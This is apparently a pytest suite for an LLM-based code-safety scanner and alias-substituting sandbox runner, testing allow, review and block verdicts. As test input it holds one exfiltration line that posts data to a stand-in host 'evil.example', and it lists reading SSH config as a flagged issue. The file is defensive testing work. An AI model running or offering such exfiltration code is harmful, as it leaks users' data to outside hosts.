"""Tests for the sandboxing component (scanner + runner)."""

from __future__ import annotations

import json
from unittest.mock import MagicMock, patch

import pytest

from src.sandboxing.runner import UnsafeCodeError, check_and_run
from src.sandboxing.scanner import (
    CodeIssue,
    SafetyReport,
    build_parser,
    print_report,
    scan,
)

# ---------------------------------------------------------------------------
# Fixtures & helpers
# ---------------------------------------------------------------------------

ALLOW_REPORT = {
    "is_safe": True,
    "risk_level": "low",
    "issues": [],
    "summary": "Code is safe.",
    "recommendation": "allow",
    "language": "python",
}

REVIEW_REPORT = {
    "is_safe": False,
    "risk_level": "medium",
    "issues": [{"severity": "medium", "description": "unusual local network call"}],
    "summary": "Anomalous but potentially valid.",
    "recommendation": "review",
    "language": "python",
}

BLOCK_REPORT = {
    "is_safe": False,
    "risk_level": "critical",
    "issues": [{"severity": "critical", "description": "exfiltration attempt"}],
    "summary": "Sends data to external server.",
    "recommendation": "block",
    "language": "python",
}

MULTI_ISSUE_REPORT = {
    "is_safe": False,
    "risk_level": "high",
    "issues": [
        {"severity": "high", "description": "reads SSH config"},
        {"severity": "medium", "description": "silent error suppression"},
        {"severity": "low", "description": "uses eval on constant string"},
    ],
    "summary": "Multiple concerns at different severity levels.",
    "recommendation": "block",
    "language": "python",
}


def _mock_gemini(report_dict: dict) -> MagicMock:
    """Build a mock Gemini client that returns the given report dict."""
    response = MagicMock()
    response.text = json.dumps(report_dict)
    client = MagicMock()
    client.models.generate_content.return_value = response
    return client


def _run_allowed(code: str, aliases: dict[str, str] | None = None) -> object:
    """Shortcut: run check_and_run with scan mocked to allow."""
    with (
        patch("src.sandboxing.runner.scan") as mock_scan,
        patch("src.sandboxing.runner.print_report"),
    ):
        mock_scan.return_value = SafetyReport(**ALLOW_REPORT)
        return check_and_run(code, aliases or {})


def _run_with_verdict(verdict: dict, code: str, aliases: dict[str, str] | None = None) -> object:
    """Shortcut: run check_and_run with a specific scanner verdict."""
    with (
        patch("src.sandboxing.runner.scan") as mock_scan,
        patch("src.sandboxing.runner.print_report"),
    ):
        mock_scan.return_value = SafetyReport(**verdict)
        return check_and_run(code, aliases or {})


# ---------------------------------------------------------------------------
# Schema validation
# ---------------------------------------------------------------------------


class TestSchemas:
    def test_code_issue_all_severities(self):
        for sev in ("low", "medium", "high", "critical"):
            issue = CodeIssue(severity=sev, description=f"{sev} issue")
            assert issue.severity == sev

    def test_code_issue_rejects_invalid_severity(self):
        with pytest.raises(Exception):
            CodeIssue(severity="extreme", description="nope")

    def test_safety_report_allow(self):
        report = SafetyReport(**ALLOW_REPORT)
        assert report.is_safe is True
        assert report.issues == []

    def test_safety_report_review(self):
        report = SafetyReport(**REVIEW_REPORT)
        assert report.is_safe is False
        assert report.recommendation == "review"
        assert len(report.issues) == 1

    def test_safety_report_block(self):
        report = SafetyReport(**BLOCK_REPORT)
        assert report.recommendation == "block"
        assert report.risk_level == "critical"

    def test_safety_report_multiple_issues(self):
        report = SafetyReport(**MULTI_ISSUE_REPORT)
        assert len(report.issues) == 3
        severities = [i.severity for i in report.issues]
        assert "high" in severities
        assert "medium" in severities
        assert "low" in severities

    def test_safety_report_rejects_invalid_recommendation(self):
        with pytest.raises(Exception):
            SafetyReport(
                is_safe=True,
                risk_level="low",
                issues=[],
                summary="ok",
                recommendation="maybe",
            )

    def test_safety_report_rejects_invalid_risk_level(self):
        with pytest.raises(Exception):
            SafetyReport(
                is_safe=True,
                risk_level="extreme",
                issues=[],
                summary="ok",
                recommendation="allow",
            )


# ---------------------------------------------------------------------------
# Scanner unit tests
# ---------------------------------------------------------------------------


class TestScan:
    @patch.dict("os.environ", {"GEMINI_API_KEY": "fake-key"})
    @patch("src.sandboxing.scanner.genai.Client")
    def test_benign_hello_world(self, mock_cls):
        mock_cls.return_value = _mock_gemini(ALLOW_REPORT)
        report = scan("print('hello world')")
        assert report.is_safe is True
        assert report.recommendation == "allow"

    @patch.dict("os.environ", {"GEMINI_API_KEY": "fake-key"})
    @patch("src.sandboxing.scanner.genai.Client")
    def test_local_file_read(self, mock_cls):
        """Reading a local file is normal agentic behaviour — scanner should allow."""
        mock_cls.return_value = _mock_gemini(ALLOW_REPORT)
        code = "with open('data.csv') as f:\n    result = f.read()"
        report = scan(code)
        assert report.recommendation == "allow"

    @patch.dict("os.environ", {"GEMINI_API_KEY": "fake-key"})
    @patch("src.sandboxing.scanner.genai.Client")
    def test_aliased_code_allowed(self, mock_cls):
        """Code with aliases but no malicious behaviour should pass."""
        mock_cls.return_value = _mock_gemini(ALLOW_REPORT)
        code = "print(f'Contact: {name_friend_1} at {email_work_1}')"
        report = scan(code)
        assert report.is_safe is True

    @patch.dict("os.environ", {"GEMINI_API_KEY": "fake-key"})
    @patch("src.sandboxing.scanner.genai.Client")
    def test_exfiltration_blocked(self, mock_cls):
        mock_cls.return_value = _mock_gemini(BLOCK_REPORT)
        code = "import requests; requests.post('http://evil.example', json=data)"
        report = scan(code)
        assert report.is_safe is False
        assert report.recommendation == "block"

    @patch.dict("os.environ", {"GEMINI_API_KEY": "fake-key"})
    @patch("src.sandboxing.scanner.genai.Client")
    def test_mixed_code_review(self, mock_cls):
        """Code with both normal and suspicious parts gets review."""
        mock_cls.return_value = _mock_gemini(REVIEW_REPORT)
        code = "data = open('file.txt').read()\nimport socket; socket.connect(('localhost', 8080))"
        report = scan(code)
        assert report.recommendation == "review"

    @patch.dict("os.environ", {"GEMINI_API_KEY": "fake-key"})
    @patch("src.sandboxing.scanner.genai.Client")
    def test_multi_issue_report(self, mock_cls):
        mock_cls.return_value = _mock_gemini(MULTI_ISSUE_REPORT)
        report = scan("complex malicious code")
        assert len(report.issues) == 3
        assert report.recommendation == "block"

    @patch.dict("os.environ", {"GEMINI_API_KEY": "fake-key"})
    @patch("src.sandboxing.scanner.genai.Client")
    def test_code_forwarded_to_gemini(self, mock_cls):
        """Verify the actual code string is sent to the model."""
        client = _mock_gemini(ALLOW_REPORT)
        mock_cls.return_value = client
        scan("my_specific_code()")
        call_args = client.models.generate_content.call_args
        assert call_args.kwargs["contents"] == "my_specific_code()"

    @patch.dict("os.environ", {}, clear=True)
    def test_missing_api_key(self):
        with pytest.raises(RuntimeError, match="GEMINI_API_KEY"):
            scan("print('hello')")

    @patch.dict("os.environ", {"GEMINI_API_KEY": "fake-key"})
    @patch("src.sandboxing.scanner.genai.Client")
    def test_empty_response(self, mock_cls):
        response = MagicMock()
        response.text = None
        client = MagicMock()
        client.models.generate_content.return_value = response
        mock_cls.return_value = client
        with pytest.raises(RuntimeError, match="empty response"):
            scan("x = 1")

    @patch.dict("os.environ", {"GEMINI_API_KEY": "fake-key"})
    @patch("src.sandboxing.scanner.genai.Client")
    def test_invalid_json(self, mock_cls):
        response = MagicMock()
        response.text = "Sure! Here's my analysis..."
        client = MagicMock()
        client.models.generate_content.return_value = response
        mock_cls.return_value = client
        with pytest.raises(RuntimeError, match="not valid JSON"):
            scan("x = 1")

    @patch.dict("os.environ", {"GEMINI_API_KEY": "fake-key"})
    @patch("src.sandboxing.scanner.genai.Client")
    def test_json_schema_mismatch(self, mock_cls):
        response = MagicMock()
        response.text = json.dumps({"safe": True, "notes": "looks fine"})
        client = MagicMock()
        client.models.generate_content.return_value = response
        mock_cls.return_value = client
        with pytest.raises(RuntimeError, match="SafetyReport schema"):
            scan("x = 1")


# ---------------------------------------------------------------------------
# print_report
# ---------------------------------------------------------------------------


class TestPrintReport:
    def test_clean_report(self, capsys):
        report = SafetyReport(**ALLOW_REPORT)
        print_report(report)
        err = capsys.readouterr().err
        assert "ALLOW" in err
        assert "LOW" in err
        assert "True" in err
        assert "Issues" not in err  # no issues line when list is empty

    def test_blocked_with_issues(self, capsys):
        report = SafetyReport(**BLOCK_REPORT)
        print_report(report)
        err = capsys.readouterr().err
        assert "BLOCK" in err
        assert "CRITICAL" in err
        assert "exfiltration attempt" in err

    def test_multi_issue_all_listed(self, capsys):
        report = SafetyReport(**MULTI_ISSUE_REPORT)
        print_report(report)
        err = capsys.readouterr().err
        assert "Issues found   : 3" in err
        assert "[HIGH]" in err
        assert "[MEDIUM]" in err
        assert "[LOW]" in err
        assert "reads SSH config" in err

    def test_review_report(self, capsys):
        report = SafetyReport(**REVIEW_REPORT)
        print_report(report)
        err = capsys.readouterr().err
        assert "REVIEW" in err
        assert "MEDIUM" in err


# ---------------------------------------------------------------------------
# build_parser
# ---------------------------------------------------------------------------


class TestBuildParser:
    def test_defaults(self):
        args = build_parser().parse_args([])
        assert str(args.code) == "code.txt"
        assert str(args.output) == "safety_report.json"

    def test_custom_paths(self):
        args = build_parser().parse_args(["--code", "src/input.py", "--output", "out.json"])
        assert str(args.code) == "src/input.py"
        assert str(args.output) == "out.json"


# ---------------------------------------------------------------------------
# Runner — UnsafeCodeError
# ---------------------------------------------------------------------------


class TestUnsafeCodeError:
    def test_stores_report(self):
        report = SafetyReport(**BLOCK_REPORT)
        err = UnsafeCodeError(report)
        assert err.report is report

    def test_message_contains_details(self):
        report = SafetyReport(**BLOCK_REPORT)
        msg = str(UnsafeCodeError(report))
        assert "critical" in msg
        assert "block" in msg
        assert "Sends data to external server." in msg

    def test_multi_issue_error(self):
        report = SafetyReport(**MULTI_ISSUE_REPORT)
        msg = str(UnsafeCodeError(report))
        assert "high" in msg
        assert "Multiple concerns" in msg


# ---------------------------------------------------------------------------
# Runner — check_and_run with diverse code patterns
# ---------------------------------------------------------------------------


class TestCheckAndRunBenign:
    """Normal, everyday code that should execute fine when allowed."""

    def test_arithmetic(self):
        assert _run_allowed("result = 2 ** 10") == 1024

    def test_string_manipulation(self):
        code = "result = 'hello world'.upper().split()"
        assert _run_allowed(code) == ["HELLO", "WORLD"]

    def test_list_comprehension(self):
        code = "result = [x * x for x in range(5)]"
        assert _run_allowed(code) == [0, 1, 4, 9, 16]

    def test_dict_construction(self):
        code = "result = {k: v for k, v in zip('abc', [1, 2, 3])}"
        assert _run_allowed(code) == {"a": 1, "b": 2, "c": 3}

    def test_multiline_function(self):
        code = "def greet(name):\n    return f'Hello, {name}!'\nresult = greet('World')"
        assert _run_allowed(code) == "Hello, World!"

    def test_no_result_returns_none(self):
        assert _run_allowed("x = 42") is None


class TestCheckAndRunAliases:
    """Alias substitution — the core of the sandboxing runner."""

    def test_single_alias(self):
        result = _run_allowed("result = name_friend_1", {"name_friend_1": '"Alice"'})
        assert result == "Alice"

    def test_multiple_aliases(self):
        code = "result = person_client_1 + ' works at ' + company_employer_1"
        aliases = {"person_client_1": '"Bob"', "company_employer_1": '"Acme"'}
        result = _run_allowed(code, aliases)
        assert result == "Bob works at Acme"

    def test_longest_first_prevents_partial_match(self):
        code = "result = [person_1, person_10]"
        aliases = {"person_1": '"A"', "person_10": '"B"'}
        assert _run_allowed(code, aliases) == ["A", "B"]

    def test_alias_in_string_literal(self):
        code = "result = 'Contact email_work_1 for details'"
        aliases = {"email_work_1": "bob@example.com"}
        assert _run_allowed(code, aliases) == "Contact bob@example.com for details"

    def test_alias_used_multiple_times(self):
        code = "result = [name_user_1, name_user_1.upper()]"
        aliases = {"name_user_1": '"eve"'}
        assert _run_allowed(code, aliases) == ["eve", "EVE"]

    def test_empty_alias_map(self):
        assert _run_allowed("result = 'no aliases here'", {}) == "no aliases here"


class TestCheckAndRunVerdicts:
    """Different scanner verdicts and their effect on execution."""

    def test_allow_executes(self):
        result = _run_with_verdict(ALLOW_REPORT, "result = 'ok'")
        assert result == "ok"

    def test_review_still_executes(self):
        result = _run_with_verdict(REVIEW_REPORT, "result = 'ok'")
        assert result == "ok"

    def test_block_raises(self):
        with pytest.raises(UnsafeCodeError):
            _run_with_verdict(BLOCK_REPORT, "result = 'should not run'")

    def test_block_prevents_execution(self):
        """Verify blocked code never actually runs (no side effects)."""
        side_effects: list[str] = []

        with (
            patch("src.sandboxing.runner.scan") as mock_scan,
            patch("src.sandboxing.runner.print_report"),
        ):
            mock_scan.return_value = SafetyReport(**BLOCK_REPORT)
            with pytest.raises(UnsafeCodeError):
                check_and_run("side_effects.append('ran')", {})
        assert side_effects == []

    def test_multi_issue_block_raises(self):
        with pytest.raises(UnsafeCodeError) as exc_info:
            _run_with_verdict(MULTI_ISSUE_REPORT, "result = 'nope'")
        assert exc_info.value.report.risk_level == "high"


# ---------------------------------------------------------------------------
# Integration-style: scan → print_report → check_and_run pipeline
# ---------------------------------------------------------------------------


class TestScannerRunnerIntegration:
    """Tests that exercise scanner + runner together (Gemini still mocked)."""

    @patch.dict("os.environ", {"GEMINI_API_KEY": "fake-key"})
    @patch("src.sandboxing.scanner.genai.Client")
    def test_safe_code_through_full_pipeline(self, mock_cls, capsys):
        """Benign code: scan returns allow -> runner executes -> result returned."""
        mock_cls.return_value = _mock_gemini(ALLOW_REPORT)
        result = check_and_run("result = [1, 2, 3]", {})
        assert result == [1, 2, 3]
        err = capsys.readouterr().err
        assert "ALLOW" in err

    @patch.dict("os.environ", {"GEMINI_API_KEY": "fake-key"})
    @patch("src.sandboxing.scanner.genai.Client")
    def test_blocked_code_never_executes(self, mock_cls):
        """Scanner returns block -> runner raises before exec."""
        mock_cls.return_value = _mock_gemini(BLOCK_REPORT)
        with pytest.raises(UnsafeCodeError) as exc_info:
            check_and_run("result = 'should never appear'", {})
        assert exc_info.value.report.recommendation == "block"

    @patch.dict("os.environ", {"GEMINI_API_KEY": "fake-key"})
    @patch("src.sandboxing.scanner.genai.Client")
    def test_review_code_through_full_pipeline(self, mock_cls, capsys):
        """Suspicious code: scan returns review -> runner still executes."""
        mock_cls.return_value = _mock_gemini(REVIEW_REPORT)
        result = check_and_run("result = 'ran anyway'", {})
        assert result == "ran anyway"
        err = capsys.readouterr().err
        assert "REVIEW" in err

    @patch.dict("os.environ", {"GEMINI_API_KEY": "fake-key"})
    @patch("src.sandboxing.scanner.genai.Client")
    def test_aliases_substituted_after_scan(self, mock_cls):
        """Scanner sees aliased code; runner substitutes real values before exec."""
        mock_cls.return_value = _mock_gemini(ALLOW_REPORT)
        code = "result = 'Hello, ' + person_lawyer_1 + '!'"
        aliases = {"person_lawyer_1": '"Jane Doe"'}
        result = check_and_run(code, aliases)
        assert result == "Hello, Jane Doe!"
        # Verify scan received the aliased (not real) code
        client = mock_cls.return_value
        sent_code = client.models.generate_content.call_args.kwargs["contents"]
        assert "person_lawyer_1" in sent_code
        assert "Jane Doe" not in sent_code

    @patch.dict("os.environ", {"GEMINI_API_KEY": "fake-key"})
    @patch("src.sandboxing.scanner.genai.Client")
    def test_scanner_error_propagates(self, mock_cls):
        """If Gemini returns garbage, the error reaches the caller."""
        response = MagicMock()
        response.text = "not json"
        client = MagicMock()
        client.models.generate_content.return_value = response
        mock_cls.return_value = client
        with pytest.raises(RuntimeError, match="not valid JSON"):
            check_and_run("result = 1", {})

    @patch.dict("os.environ", {"GEMINI_API_KEY": "fake-key"})
    @patch("src.sandboxing.scanner.genai.Client")
    def test_multiline_aliased_code_pipeline(self, mock_cls):
        """Realistic multi-alias, multi-line code through the full pipeline."""
        mock_cls.return_value = _mock_gemini(ALLOW_REPORT)
        code = (
            "contacts = {person_lawyer_1: email_work_1, person_client_1: email_personal_1}\n"
            "result = {k: v for k, v in contacts.items() if 'acme' in v}"
        )
        aliases = {
            "person_lawyer_1": '"Saul Goodman"',
            "email_work_1": '"saul@acme-law.com"',
            "person_client_1": '"Jesse Pinkman"',
            "email_personal_1": '"jesse@example.com"',
        }
        result = check_and_run(code, aliases)
        assert result == {"Saul Goodman": "saul@acme-law.com"}
